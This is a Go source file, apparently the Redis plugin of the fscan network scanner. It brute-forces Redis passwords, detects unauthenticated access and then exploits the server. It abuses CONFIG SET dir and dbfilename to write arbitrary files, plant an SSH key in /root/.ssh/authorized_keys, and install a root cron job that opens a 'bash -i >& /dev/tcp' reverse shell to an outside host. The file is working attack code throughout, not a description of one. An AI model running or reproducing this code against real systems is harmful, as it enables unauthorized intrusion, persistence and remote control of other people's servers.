//go:build plugin_redis || !plugin_selective

package services

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"net"
	"os"
	"path"
	"strings"
	"time"

	"github.com/shadow1ng/fscan/common"
	"github.com/shadow1ng/fscan/common/i18n"
	"github.com/shadow1ng/fscan/plugins"
)

// RedisPlugin Redis
type RedisPlugin struct {
	plugins.BasePlugin
}

// NewRedisPlugin Redis
func NewRedisPlugin() *RedisPlugin {
	return &RedisPlugin{
		BasePlugin: plugins.NewBasePlugin("redis"),
	}
}

// Scan Redis
func (p *RedisPlugin) Scan(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *ScanResult {
	target := info.Target()

	//
	if config.DisableBrute {
		return p.identifyService(ctx, info, config, state)
	}

	//
	if result := p.testUnauthorizedAccess(ctx, info, config, state); result != nil && result.Success {
		common.LogVuln(i18n.Tr("redis_unauth_success", target)) //nolint:govet

		//
		if p.shouldExploit(config) {
			p.exploitWithPassword(ctx, info, "", config)
		}
		return result
	}

	//
	credentials := GenerateCredentials("redis", config)

	//
	authFn := p.createAuthFunc(info, config, state)
	testConfig := DefaultConcurrentTestConfig(config)
	testConfig.Concurrency = 20 // Redis

	result := TestCredentialsConcurrently(ctx, credentials, authFn, "redis", testConfig)

	//
	if result.Success {
		common.LogVuln(i18n.Tr("redis_scan_success", target, result.Password)) //nolint:govet

		//
		if p.shouldExploit(config) {
			p.exploitWithPassword(ctx, info, result.Password, config)
		}
	}

	return result
}

// createAuthFunc Redis
func (p *RedisPlugin) createAuthFunc(info *common.HostInfo, config *common.Config, state *common.State) AuthFunc {
	return func(ctx context.Context, cred Credential) *AuthResult {
		return p.doRedisAuth(ctx, info, cred, config, state)
	}
}

// doRedisAuth Redis
func (p *RedisPlugin) doRedisAuth(ctx context.Context, info *common.HostInfo, cred Credential, config *common.Config, state *common.State) *AuthResult {
	target := info.Target()
	timeout := config.Timeout

	// TCP
	conn, err := common.WrapperTcpWithTimeout("tcp", target, timeout)
	if err != nil {
		state.IncrementTCPFailedPacketCount()
		return &AuthResult{
			Success:   false,
			ErrorType: classifyRedisErrorType(err),
			Error:     err,
		}
	}

	//
	if cred.Password != "" {
		authCmd := fmt.Sprintf("AUTH %s\r\n", cred.Password)

		_ = conn.SetWriteDeadline(time.Now().Add(timeout))
		if _, writeErr := conn.Write([]byte(authCmd)); writeErr != nil {
			_ = conn.Close()
			return &AuthResult{
				Success:   false,
				ErrorType: ErrorTypeNetwork,
				Error:     writeErr,
			}
		}

		_ = conn.SetReadDeadline(time.Now().Add(timeout))
		response := make([]byte, 512)
		n, readErr := conn.Read(response)
		if readErr != nil {
			_ = conn.Close()
			return &AuthResult{
				Success:   false,
				ErrorType: ErrorTypeNetwork,
				Error:     readErr,
			}
		}

		responseStr := string(response[:n])
		if !strings.Contains(responseStr, "+OK") {
			_ = conn.Close()
			errType := ErrorTypeUnknown
			if strings.Contains(responseStr, "WRONGPASS") ||
				strings.Contains(responseStr, "invalid password") ||
				strings.Contains(responseStr, "ERR AUTH") ||
				strings.Contains(responseStr, "NOAUTH") {
				errType = ErrorTypeAuth
			}
			return &AuthResult{
				Success:   false,
				ErrorType: errType,
				Error:     fmt.Errorf("redis: %s", strings.TrimSpace(responseStr)),
			}
		}
	}

	// PING
	pingCmd := "PING\r\n"
	_ = conn.SetWriteDeadline(time.Now().Add(timeout))
	if _, pingWriteErr := conn.Write([]byte(pingCmd)); pingWriteErr != nil {
		_ = conn.Close()
		return &AuthResult{
			Success:   false,
			ErrorType: ErrorTypeNetwork,
			Error:     pingWriteErr,
		}
	}

	_ = conn.SetReadDeadline(time.Now().Add(timeout))
	response := make([]byte, 512)
	n, pingReadErr := conn.Read(response)
	if pingReadErr != nil {
		_ = conn.Close()
		return &AuthResult{
			Success:   false,
			ErrorType: ErrorTypeNetwork,
			Error:     pingReadErr,
		}
	}

	responseStr := string(response[:n])
	if !strings.Contains(responseStr, "PONG") {
		_ = conn.Close()
		state.IncrementTCPFailedPacketCount()
		return &AuthResult{
			Success:   false,
			ErrorType: ErrorTypeUnknown,
			Error:     fmt.Errorf("redis PING: %s", strings.TrimSpace(responseStr)),
		}
	}

	state.IncrementTCPSuccessPacketCount()
	return &AuthResult{
		Success:   true,
		Conn:      conn,
		ErrorType: ErrorTypeUnknown,
		Error:     nil,
	}
}

// classifyRedisErrorType Redis
func classifyRedisErrorType(err error) ErrorType {
	if err == nil {
		return ErrorTypeUnknown
	}

	redisAuthErrors := []string{
		"wrongpass",
		"invalid password",
		"err auth",
		"noauth authentication required",
		"",
	}

	return ClassifyError(err, redisAuthErrors, CommonNetworkErrors)
}

// testUnauthorizedAccess
func (p *RedisPlugin) testUnauthorizedAccess(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *ScanResult {
	emptyCred := Credential{Username: "", Password: ""}

	result := p.doRedisAuth(ctx, info, emptyCred, config, state)
	if result.Success {
		if result.Conn != nil {
			_ = result.Conn.Close()
		}
		return &ScanResult{
			Type:    plugins.ResultTypeVuln,
			Success: true,
			Service: "redis",
			VulInfo: "",
		}
	}

	return nil
}

// exploitWithPassword
func (p *RedisPlugin) exploitWithPassword(ctx context.Context, info *common.HostInfo, password string, config *common.Config) {
	target := info.Target()

	conn, err := common.WrapperTcpWithTimeout("tcp", target, config.Timeout)
	if err != nil {
		common.LogError(i18n.Tr("redis_reconnect_failed", err))
		return
	}
	defer func() { _ = conn.Close() }()

	//
	if password != "" {
		authCmd := fmt.Sprintf("AUTH %s\r\n", password)
		_ = conn.SetWriteDeadline(time.Now().Add(config.Timeout))
		if _, writeErr := conn.Write([]byte(authCmd)); writeErr != nil {
			return
		}
		_ = conn.SetReadDeadline(time.Now().Add(config.Timeout))
		response := make([]byte, 512)
		if _, readErr := conn.Read(response); readErr != nil {
			return
		}
	}

	p.exploit(ctx, info, conn, password, config)
}

// identifyService
func (p *RedisPlugin) identifyService(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *ScanResult {
	target := info.Target()
	timeout := config.Timeout

	conn, err := common.WrapperTcpWithTimeout("tcp", target, timeout)
	if err != nil {
		state.IncrementTCPFailedPacketCount()
		return &ScanResult{
			Success: false,
			Service: "redis",
			Error:   err,
		}
	}
	defer func() { _ = conn.Close() }()

	// PING
	pingCmd := "PING\r\n"
	_ = conn.SetWriteDeadline(time.Now().Add(timeout))
	if _, writeErr := conn.Write([]byte(pingCmd)); writeErr != nil {
		return &ScanResult{
			Success: false,
			Service: "redis",
			Error:   writeErr,
		}
	}

	_ = conn.SetReadDeadline(time.Now().Add(timeout))
	response := make([]byte, 512)
	n, readErr := conn.Read(response)
	if readErr != nil {
		return &ScanResult{
			Success: false,
			Service: "redis",
			Error:   readErr,
		}
	}

	responseStr := string(response[:n])
	var banner string

	if strings.Contains(responseStr, "PONG") {
		banner = "Redis (PONG)"
	} else if strings.Contains(responseStr, "-NOAUTH") {
		banner = "Redis ()"
	} else if strings.Contains(responseStr, "-ERR") {
		banner = "Redis ()"
	} else {
		banner = "Redis"
	}

	state.IncrementTCPSuccessPacketCount()
	common.LogSuccess(i18n.Tr("redis_service_identified", target, banner)) //nolint:govet

	return &ScanResult{
		Type:    plugins.ResultTypeService,
		Success: true,
		Service: "redis",
		Banner:  banner,
	}
}

// =============================================================================
// Redis
// =============================================================================

// shouldExploit
func (p *RedisPlugin) shouldExploit(config *common.Config) bool {
	return !config.Redis.Disabled &&
		(config.Redis.File != "" ||
			config.Redis.Shell != "" ||
			(config.Redis.WritePath != "" &&
				(config.Redis.WriteContent != "" || config.Redis.WriteFile != "")))
}

// exploit Redis
func (p *RedisPlugin) exploit(ctx context.Context, info *common.HostInfo, conn net.Conn, password string, config *common.Config) {
	if config.Redis.Disabled {
		return
	}

	_ = conn.SetDeadline(time.Time{})

	dbfilename, dir, err := p.getConfig(conn)
	if err != nil {
		common.LogError(i18n.Tr("redis_config_failed", err))
		return
	}

	select {
	case <-ctx.Done():
		return
	default:
	}

	//
	if config.Redis.WritePath != "" && config.Redis.WriteContent != "" {
		dirPath := path.Dir(config.Redis.WritePath)
		fileName := path.Base(config.Redis.WritePath)

		if success, _, writeErr := p.writeCustomFile(conn, dirPath, fileName, config.Redis.WriteContent); writeErr != nil {
			common.LogError(i18n.Tr("redis_write_failed", writeErr))
		} else if success {
			common.LogVuln(i18n.Tr("redis_write_success", config.Redis.WritePath))
		}
	}

	//
	if config.Redis.WritePath != "" && config.Redis.WriteFile != "" {
		fileContent, readErr := os.ReadFile(config.Redis.WriteFile)
		if readErr != nil {
			common.LogError(i18n.Tr("redis_read_failed", readErr))
		} else {
			dirPath := path.Dir(config.Redis.WritePath)
			fileName := path.Base(config.Redis.WritePath)

			if success, _, writeErr := p.writeCustomFile(conn, dirPath, fileName, string(fileContent)); writeErr != nil {
				common.LogError(i18n.Tr("redis_write_failed", writeErr))
			} else if success {
				common.LogVuln(i18n.Tr("redis_file_write_success", config.Redis.WriteFile, config.Redis.WritePath))
			}
		}
	}

	// SSH
	if config.Redis.File != "" {
		if success, _, keyErr := p.writeKey(conn, config.Redis.File); keyErr != nil {
			common.LogError(i18n.Tr("redis_ssh_key_failed", keyErr))
		} else if success {
			common.LogVuln(i18n.GetText("redis_ssh_key_success"))
		}
	}

	//
	if config.Redis.Shell != "" {
		if success, _, cronErr := p.writeCron(conn, config.Redis.Shell); cronErr != nil {
			common.LogError(i18n.Tr("redis_cron_failed", cronErr))
		} else if success {
			common.LogVuln(i18n.GetText("redis_cron_success"))
		}
	}

	//
	if err = p.recoverDB(dbfilename, dir, conn); err != nil {
		common.LogError(i18n.Tr("redis_restore_failed", err))
	}
}

// =============================================================================
// Redis
// =============================================================================

func (p *RedisPlugin) readReply(conn net.Conn) (string, error) {
	_ = conn.SetReadDeadline(time.Now().Add(time.Second))
	bytes, err := io.ReadAll(conn)
	if len(bytes) > 0 {
		err = nil
	}
	return string(bytes), err
}

// sendCmd RedisOK
func (p *RedisPlugin) sendCmd(conn net.Conn, cmd string) (text string, ok bool, err error) {
	if _, err = conn.Write([]byte(cmd)); err != nil {
		return "", false, err
	}
	text, err = p.readReply(conn)
	if err != nil {
		return text, false, err
	}
	return text, strings.Contains(text, "OK"), nil
}

func (p *RedisPlugin) getConfig(conn net.Conn) (dbfilename string, dir string, err error) {
	if _, err = conn.Write([]byte("CONFIG GET dbfilename\r\n")); err != nil {
		return
	}
	text, err := p.readReply(conn)
	if err != nil {
		return
	}

	text1 := strings.Split(text, "\r\n")
	if len(text1) > 2 {
		dbfilename = text1[len(text1)-2]
	} else {
		dbfilename = text1[0]
	}

	if _, err = conn.Write([]byte("CONFIG GET dir\r\n")); err != nil {
		return
	}
	text, err = p.readReply(conn)
	if err != nil {
		return
	}

	text1 = strings.Split(text, "\r\n")
	if len(text1) > 2 {
		dir = text1[len(text1)-2]
	} else {
		dir = text1[0]
	}

	exploitPaths := []string{"/root/.ssh", "/var/spool/cron", "/var/www/html", "/tmp"}
	for _, exploitPath := range exploitPaths {
		if strings.HasPrefix(dir, exploitPath) {
			dir = "/data"
			dbfilename = "dump.rdb"
			break
		}
	}

	return
}

func (p *RedisPlugin) recoverDB(dbfilename string, dir string, conn net.Conn) (err error) {
	if _, err = fmt.Fprintf(conn, "CONFIG SET dbfilename %s\r\n", dbfilename); err != nil {
		return
	}
	if _, err = p.readReply(conn); err != nil {
		return
	}

	if _, err = fmt.Fprintf(conn, "CONFIG SET dir %s\r\n", dir); err != nil {
		return
	}
	if _, err = p.readReply(conn); err != nil {
		return
	}

	return
}

func (p *RedisPlugin) readFile(filename string) (string, error) {
	file, err := os.Open(filename)
	if err != nil {
		return "", err
	}
	defer func() { _ = file.Close() }()

	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		text := strings.TrimSpace(scanner.Text())
		if text != "" {
			return text, nil
		}
	}
	return "", err
}

func (p *RedisPlugin) writeCustomFile(conn net.Conn, dirPath, fileName, content string) (flag bool, text string, err error) {
	//
	text, ok, err := p.sendCmd(conn, fmt.Sprintf("CONFIG SET dir %s\r\n", dirPath))
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	//
	text, ok, err = p.sendCmd(conn, fmt.Sprintf("CONFIG SET dbfilename %s\r\n", fileName))
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	//
	safeContent := strings.ReplaceAll(content, "\"", "\\\"")
	safeContent = strings.ReplaceAll(safeContent, "\n", "\\n")
	text, ok, err = p.sendCmd(conn, fmt.Sprintf("set x \"%s\"\r\n", safeContent))
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	//
	text, ok, err = p.sendCmd(conn, "save\r\n")
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	return true, p.truncateText(text), nil
}

// truncateText 50
func (p *RedisPlugin) truncateText(text string) string {
	text = strings.TrimSpace(text)
	if len(text) > 50 {
		return text[:50]
	}
	return text
}

func (p *RedisPlugin) writeKey(conn net.Conn, filename string) (flag bool, text string, err error) {
	//
	text, ok, err := p.sendCmd(conn, "CONFIG SET dir /root/.ssh/\r\n")
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	//
	text, ok, err = p.sendCmd(conn, "CONFIG SET dbfilename authorized_keys\r\n")
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	//
	key, err := p.readFile(filename)
	if err != nil {
		return false, fmt.Sprintf(" %s : %v", filename, err), err
	}
	if len(key) == 0 {
		return false, fmt.Sprintf(" %s ", filename), nil
	}

	//
	text, ok, err = p.sendCmd(conn, fmt.Sprintf("set x \"\\n\\n\\n%v\\n\\n\\n\"\r\n", key))
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	//
	text, ok, err = p.sendCmd(conn, "save\r\n")
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	return true, p.truncateText(text), nil
}

func (p *RedisPlugin) writeCron(conn net.Conn, host string) (flag bool, text string, err error) {
	// cron
	text, ok, err := p.sendCmd(conn, "CONFIG SET dir /var/spool/cron/crontabs/\r\n")
	if err != nil {
		return false, p.truncateText(text), err
	}
	if !ok {
		//
		text, ok, err = p.sendCmd(conn, "CONFIG SET dir /var/spool/cron/\r\n")
		if err != nil || !ok {
			return false, p.truncateText(text), err
		}
	}

	//
	text, ok, err = p.sendCmd(conn, "CONFIG SET dbfilename root\r\n")
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	//
	target := strings.Split(host, ":")
	if len(target) < 2 {
		return false, "", nil
	}
	scanIp, scanPort := target[0], target[1]

	// cron
	cronCmd := fmt.Sprintf("set xx \"\\n* * * * * bash -i >& /dev/tcp/%v/%v 0>&1\\n\"\r\n", scanIp, scanPort)
	text, ok, err = p.sendCmd(conn, cronCmd)
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	//
	text, ok, err = p.sendCmd(conn, "save\r\n")
	if err != nil || !ok {
		return false, p.truncateText(text), err
	}

	return true, p.truncateText(text), nil
}

func init() {
	RegisterPluginWithPorts("redis", func() Plugin {
		return NewRedisPlugin()
	}, []int{6379, 6380, 6381, 16379, 26379})
}
